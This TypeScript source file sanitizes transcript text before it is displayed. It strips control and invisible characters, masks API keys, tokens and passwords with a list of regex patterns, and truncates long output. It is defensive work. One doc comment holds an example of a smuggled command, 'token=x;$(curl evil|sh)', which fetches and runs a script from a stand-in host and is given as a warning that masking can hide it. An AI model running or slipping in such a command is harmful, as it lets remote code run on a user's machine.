// Sanitizing of everything that goes from a transcript to the screen: no control characters, no invisible
// or bidirectional characters, keys and passwords masked, and the length capped. None of this is stored:
// it is only displayed.

import { INVISIBLE_CLASS } from '../../plugin/hooks/protocol.ts';

// eslint-disable-next-line no-control-regex -- control characters are removed on purpose
const CONTROL_CHARS = /[\u0000-\u0008\u000b\u000c\u000e-\u001f\u007f-\u009f]/g;
/** Invisible, bidirectional and "tag" characters: the list lives in the protocol file, shared with the hook. */
const INVISIBLE_CHARS = new RegExp(`[${INVISIBLE_CLASS}]`, 'gu');

const HIDDEN = '[hidden]';

/** A word that names a secret, as one part of a name: `password`, `db_password`, `client-secret`, `x-api-key`. */
const SECRET_WORD = '(?:pass(?:word|wd|phrase)|pwd|contraseña|token(?!s)|secret|api[_-]?key|apikey|access[_-]?key|private[_-]?key|clave|credentials?)';
/** The value of a secret: everything inside the quotes when it is quoted, else up to the next space. */
const SECRET_VALUE = `(?:"[^"\\n]{4,400}"|'[^'\\n]{4,400}'|[^\\s"']{6,400})`;
/** What an earlier pattern already hid is not hidden again (the second time would take the text after it too). */
const NOT_HIDDEN = '(?!\\[hidden\\])';
/**
 * The same, also when it is short (`PGPASSWORD=admin`, `password=1234`): after a name that says "password". Words that are
 * not a value (`password: null`) stay.
 */
const SHORT_SECRET_VALUE = `(?!(?:null|none|true|false|undefined|yes|no)\\b)(?:"[^"\\n]{1,400}"|'[^'\\n]{1,400}'|[^\\s"']{3,400})`;

/**
 * Common shapes of keys and secrets. A pattern with a capture group keeps that prefix
 * ("Bearer ", "password=") and only hides the value after it.
 *
 * Every pattern must run in time proportional to the text: this runs on text other programs wrote. So a pattern that
 * needs something AFTER a long run of characters starts only at the beginning of that run (the `(?<!...)` in front), and
 * the runs have a maximum length.
 */
const SECRET_PATTERNS: readonly RegExp[] = [
  /\bsk-ant-[A-Za-z0-9_-]{8,}/g,
  /\bsk-(?:proj-|live_|test_)?[A-Za-z0-9_-]{20,}/g,
  /\b(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9]{20,}/g,
  /\bgithub_pat_[A-Za-z0-9_]{20,}/g,
  /\bglpat-[A-Za-z0-9_-]{16,}/g,
  /\bnpm_[A-Za-z0-9]{30,}/g,
  /\bhf_[A-Za-z0-9]{30,}/g,
  /\bre_(?=[A-Za-z0-9_]{0,60}\d)[A-Za-z0-9_]{20,}/g,
  /(?<![A-Za-z0-9_.-])SG\.[A-Za-z0-9_-]{16,200}\.[A-Za-z0-9_-]{16,200}/g,
  /\bya29\.[A-Za-z0-9_-]{20,}/g,
  /\bxox[abprs]-[A-Za-z0-9-]{10,}/g,
  /\bAKIA[0-9A-Z]{16}\b/g,
  /\bAIza[0-9A-Za-z_-]{30,}/g,
  /\b(?:rk|pk|sk|whsec)_(?:live|test)_[A-Za-z0-9]{10,}/g,
  /(?<![A-Za-z0-9_-])eyJ[A-Za-z0-9_-]{10,4096}\.[A-Za-z0-9_-]{10,4096}\.[A-Za-z0-9_-]{10,4096}/g,
  /-----BEGIN [A-Z ]{0,40}PRIVATE KEY-----[\s\S]*?(?:-----END [A-Z ]{0,40}PRIVATE KEY-----|$)/g,
  /(\bBearer\s{1,20})[A-Za-z0-9._~+/=-]{12,}/gi,
  // An Authorization header of any scheme: `Authorization: Basic dXNlcjpjbGF2ZQ==`.
  /(\bAuthorization["']?\s{0,20}[:=]\s{0,20}["']?(?:[A-Za-z]{1,20}\s{1,20})?)[^\s"']{8,}/gi,
  // The password inside an address: `postgres://user:password@host`, also with no user (`redis://:password@host`).
  /((?<![A-Za-z0-9+.-])[A-Za-z][A-Za-z0-9+.-]{0,30}:\/\/[^\s/:@]{0,200}:)[^\s/@]{1,400}(?=@)/g,
  // `curl -u user:password`.
  /((?:^|\s)(?:-u|--user)(?:=|\s{1,20})["']?[^\s:"']{1,200}:)[^\s"']{1,400}/g,
  // `mysql -pPASSWORD` (also mysqldump, mysqladmin, mariadb).
  /(\b(?:mysql|mysqldump|mysqladmin|mariadb)\b[^\n|;&]{0,200}?\s-p)[^\s-][^\s]{0,400}/g,
  // Programs whose short option takes the password as the next word: `sshpass -p secret`, `docker login -u me -p secret`,
  // `redis-cli -a secret`.
  /(\b(?:sshpass|docker\s{1,20}login|podman\s{1,20}login|redis-cli)\b[^\n|;&]{0,200}?\s(?:-p|-a)\s{1,20}["']?)[^\s"'-][^\s"']{0,400}/g,
  // A setting given as two words: `aws configure set aws_secret_access_key VALUE`, `npm config set //host/:_authToken VALUE`.
  /(\bconfig(?:ure)?\s{1,20}set\s{1,20}[^\s=]{0,200}?(?:secret|token|password|passwd|api[_-]?key|access[_-]?key)[^\s=]{0,100}\s{1,20}["']?)[^\s"']{1,400}/gi,
  // An option that takes the secret as the next word: `--password hunter2`, `--api-key abc`.
  new RegExp(`(--(?:[A-Za-z0-9]{1,40}-){0,6}${SECRET_WORD}(?:-[A-Za-z0-9]{1,40}){0,6}\\s{1,20})${SECRET_VALUE.replace('{6,400}', '{3,400}')}`, 'gi'),
  // `name = value` and `name: value`, where one part of the name is a secret word: password=, DB_PASSWORD=, client_secret:,
  // "password": "...". Includes the Spanish words "contraseña" and "clave" because transcripts can be in either language.
  // A password is often short: `password=1234`, `db_pass: abc`.
  new RegExp(`((?<![A-Za-z0-9_.-])(?:[A-Za-z0-9]{1,40}[_.-]{1,3}){0,6}(?:pass(?:word|wd|phrase)?|contraseña)(?:[_-]{1,3}[A-Za-z0-9]{1,40}){0,6}["']?\\s{0,20}[:=]\\s{0,20})${SHORT_SECRET_VALUE}`, 'gi'),
  new RegExp(`((?<![A-Za-z0-9_.-])(?:[A-Za-z0-9]{1,40}[_.-]{1,3}){0,6}(?:${SECRET_WORD}|pass)(?:[_-]{1,3}[A-Za-z0-9]{1,40}){0,6}["']?\\s{0,20}[:=]\\s{0,20})${NOT_HIDDEN}${SECRET_VALUE}`, 'gi'),
  // Environment names where the word is glued to the rest: PGPASSWORD=, MYSQL_PWD=, AWS_SECRET_ACCESS_KEY=. The value may
  // be short. (PWD and OLDPWD alone are the shell's working folder, not a password.)
  new RegExp(`((?<![A-Za-z0-9_])(?!(?:OLD)?PWD\\b)[A-Z0-9_]{0,60}(?:PASSWORD|PASSWD|PWD|SECRET|TOKEN(?!S)|APIKEY|API_KEY)[A-Z0-9_]{0,60}\\s{0,20}[:=]\\s{0,20})${NOT_HIDDEN}${SHORT_SECRET_VALUE}`, 'g'),
];


export function maskSecrets(text: string): string {
  let output = text;
  for (const pattern of SECRET_PATTERNS) {
    output = output.replace(pattern, (_whole: string, prefix?: unknown) =>
      typeof prefix === 'string' ? `${prefix}${HIDDEN}` : HIDDEN,
    );
  }
  return output;
}

export interface Sanitized {
  /** The text ready to display, or null when the input is not a string or nothing is left. */
  readonly text: string | null;
  /**
   * True when what is shown is NOT everything there was: a secret was masked, characters were stripped or the text was
   * cut. Collapsing runs of spaces does not count. Whoever asks a person to approve something must check this: a
   * mask can hide a real command (`token=x;$(curl evil|sh)` is shown as `token=[hidden]`).
   */
  readonly altered: boolean;
  /** True when the end is missing because the text was longer than the maximum (then `altered` is true as well). */
  readonly cut: boolean;
}

/** How much past `max` is looked at: enough to tell "there was more" without reading megabytes nobody will see. */
const LOOKAHEAD = 2_048;

/** Like `sanitize`, but also says whether what is shown is less than what there was. */
export function sanitizeChecked(text: unknown, max: number, oneLine = false): Sanitized {
  if (typeof text !== 'string') return { text: null, altered: false, cut: false };
  // Only the start can be shown, so only the start is cleaned: the cost does not grow with what a program sends.
  const tooLong = text.length > max + LOOKAHEAD;
  const head = (tooLong ? text.slice(0, max + LOOKAHEAD) : text).replace(/\r\n/g, '\n');
  // A carriage return alone would draw over the start of its line in a terminal: it is shown as a line break, and counted.
  const stripped = head.replace(CONTROL_CHARS, '').replace(INVISIBLE_CHARS, '').replace(/\r/g, '\n');
  const masked = maskSecrets(stripped);
  let clean = masked;
  if (oneLine) clean = clean.replace(/\s+/g, ' ');
  clean = clean.trim();
  const altered = tooLong || stripped.length !== head.length || head.includes('\r') || masked !== stripped;
  if (clean === '') return { text: null, altered, cut: tooLong };
  if (clean.length > max) return { text: `${clean.slice(0, max - 1)}…`, altered: true, cut: true };
  return { text: tooLong ? `${clean}…` : clean, altered, cut: tooLong };
}

/**
 * Text ready to display: no control or invisible characters, secrets masked, and cut to `max`
 * characters. `oneLine` collapses line breaks and runs of spaces (for single-line labels).
 * Returns null when the input is not a string or nothing is left after cleaning.
 */
export function sanitize(text: unknown, max: number, oneLine = false): string | null {
  return sanitizeChecked(text, max, oneLine).text;
}

/** Would the text be cut with this maximum? */
export function isTruncated(text: string, max: number): boolean {
  return text.length > max;
}
